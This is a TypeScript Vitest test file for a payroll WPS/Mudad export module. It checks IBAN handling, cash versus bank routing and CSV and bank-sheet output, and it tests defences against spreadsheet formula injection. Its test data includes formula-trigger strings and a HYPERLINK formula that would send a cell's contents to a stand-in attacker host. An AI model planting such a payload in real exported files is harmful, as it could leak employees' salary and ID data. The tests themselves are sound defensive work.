import { describe, expect, it } from 'vitest';
import {
  bankRows,
  buildWpsExport,
  mudadRows,
  toBankWpsAoa,
  toMudadCsv,
  WPS_COLUMNS,
  type WpsEmployeeInput,
  type WpsEstablishment,
} from './wpsExport';

const VALID_IBAN = 'SA0380000000608010167519'; // 24 chars, bank code 80

const baseEmp = (over: Partial<WpsEmployeeInput> = {}): WpsEmployeeInput => ({
  employeeId: 'e1',
  name: 'أحمد السيد',
  nationalId: '1234567890',
  iban: VALID_IBAN,
  paymentMethod: 'bank',
  basicSalary: 3000,
  otherAllowances: 500,
  deductions: 200,
  netSalary: 3300,
  // Authoritative Qiwa contractual components (present → not blocked).
  qiwa: { basic: 3000, housing: 0, transport: 0, otherCash: 0 },
  ...over,
});

describe('buildWpsExport', () => {
  it('marks a valid bank employee as bank-eligible and derives the bank code', () => {
    const result = buildWpsExport([baseEmp()]);
    expect(result.bankExcluded).toHaveLength(0);
    expect(result.rows).toHaveLength(1);
    expect(result.rows[0].bankEligible).toBe(true);
    expect(result.rows[0].bankCode).toBe('80');
    expect(result.rows[0].housingAllowance).toBe(0);
  });

  it('includes cash employees for Mudad but keeps them out of the bank file', () => {
    const result = buildWpsExport([baseEmp({ paymentMethod: 'cash', iban: '' })]);
    // Mudad set = everyone
    expect(mudadRows(result)).toHaveLength(1);
    expect(mudadRows(result)[0].paymentMethod).toBe('cash');
    // Bank file excludes them
    expect(bankRows(result)).toHaveLength(0);
    expect(result.bankExcluded).toEqual([{ name: 'أحمد السيد', reason: 'payment_method_cash' }]);
  });

  it('keeps a bank employee with an invalid IBAN in Mudad but out of the bank file', () => {
    const result = buildWpsExport([baseEmp({ iban: 'SA123' })]);
    expect(mudadRows(result)).toHaveLength(1);
    expect(bankRows(result)).toHaveLength(0);
    expect(result.bankExcluded[0].reason).toBe('invalid_iban');
    expect(result.rows[0].iban).toBe(''); // invalid IBAN not carried through
  });

  it('drops employees with no national id (cannot be filed anywhere)', () => {
    const result = buildWpsExport([baseEmp({ nationalId: '  ' })]);
    expect(result.rows).toHaveLength(0);
    expect(result.dropped[0].reason).toBe('missing_national_id');
  });

  it('warns when net salary is below 50% of gross', () => {
    // gross = 3500; net 1000 < 1750 → warning, still included
    const result = buildWpsExport([baseEmp({ deductions: 2500, netSalary: 1000 })]);
    expect(result.rows).toHaveLength(1);
    expect(result.warnings).toEqual([{ name: 'أحمد السيد', reason: 'net_below_half_gross' }]);
  });
});

describe('toMudadCsv', () => {
  it('includes a payment-method column and one row per employee', () => {
    const result = buildWpsExport([baseEmp(), baseEmp({ name: 'سالم', paymentMethod: 'cash', iban: '' })]);
    const csv = toMudadCsv(mudadRows(result), '2026-07');
    const lines = csv.split('\r\n');
    expect(lines).toHaveLength(3); // header + 2
    expect(lines[0]).toContain('طريقة الدفع');
    expect(lines[0].endsWith('الشهر')).toBe(true);
    expect(lines[2]).toContain('نقدي');
  });
});

describe('toBankWpsAoa', () => {
  it('prepends the establishment header block before the employee table', () => {
    const est: WpsEstablishment = {
      companyName: 'شركة التوصيل',
      molEstablishmentNumber: '700123',
      employerIban: VALID_IBAN,
      employerBankCode: '80',
    };
    const result = buildWpsExport([baseEmp()]);
    const aoa = toBankWpsAoa(bankRows(result), est, '2026-07');
    expect(aoa[1]).toEqual(['المنشأة', 'شركة التوصيل']);
    const headerIdx = aoa.findIndex((r) => r[0] === WPS_COLUMNS[0].label);
    expect(headerIdx).toBeGreaterThan(0);
    expect(aoa[headerIdx + 1][0]).toBe('1234567890');
  });
});

describe('toMudadCsv — spreadsheet formula injection (CWE-1236)', () => {
  // The WPS/Mudad file carries names, national IDs, IBANs and net salaries, and
  // finance staff open it in Excel before uploading it to the bank/government
  // portal. Employee names are user-supplied (typed, or imported from the Arabic
  // employee Excel template), so a name that starts with a formula trigger must
  // not be evaluated on the reviewer's machine.
  it.each(['=1+1', '+1', '-1', '@SUM(A1)', '\tinjected', '\rinjected'])(
    'prefixes %j so a spreadsheet does not evaluate it',
    (name) => {
      const csv = toMudadCsv(mudadRows(buildWpsExport([baseEmp({ name })])), '2026-07');
      // Read the name column back out of the data row rather than pattern-matching
      // the whole document: the value itself may contain regex metacharacters.
      const nameIndex = WPS_COLUMNS.findIndex((c) => c.key === 'name');
      const dataRow = csv.split('\r\n')[1];
      const raw = dataRow.split(',')[nameIndex];
      // A value containing \r or \n also gets structurally quoted, so strip the
      // surrounding quotes before asserting on the neutralisation itself.
      const field = raw.startsWith('"') ? raw.slice(1, -1).replaceAll('""', '"') : raw;
      expect(field).toBe(`'${name}`);
    },
  );

  it('neutralises a data-exfiltration formula while keeping CSV structure intact', () => {
    const name = '=HYPERLINK("http://attacker.example/?d="&C2,"open")';
    const csv = toMudadCsv(mudadRows(buildWpsExport([baseEmp({ name })])), '2026-07');
    expect(csv).not.toMatch(/(^|,)=HYPERLINK/m);
    // Contains a comma and quotes, so it must also be quoted and quote-doubled.
    expect(csv).toContain(`"'=HYPERLINK(""http://attacker.example/?d=""&C2,""open"")"`);
    // Header + exactly one data row — no injected rows.
    expect(csv.split('\r\n')).toHaveLength(2);
  });

  it('leaves ordinary names and numeric columns untouched', () => {
    const csv = toMudadCsv(mudadRows(buildWpsExport([baseEmp()])), '2026-07');
    expect(csv).toContain('أحمد السيد');
    expect(csv).not.toContain("'أحمد");
    // A negative number would trip the '-' trigger, so money must stay numeric.
    expect(csv).not.toMatch(/'\d/);
  });

  it('still escapes commas, quotes and newlines (structural escaping preserved)', () => {
    const csv = toMudadCsv(
      mudadRows(buildWpsExport([baseEmp({ name: 'Ali, "Abu" Khalid\nSecond' })])),
      '2026-07',
    );
    expect(csv).toContain('"Ali, ""Abu"" Khalid\nSecond"');
    // The embedded newline is inside a quoted field, so it must not create a row.
    expect(csv.split('\r\n')).toHaveLength(2);
  });
});
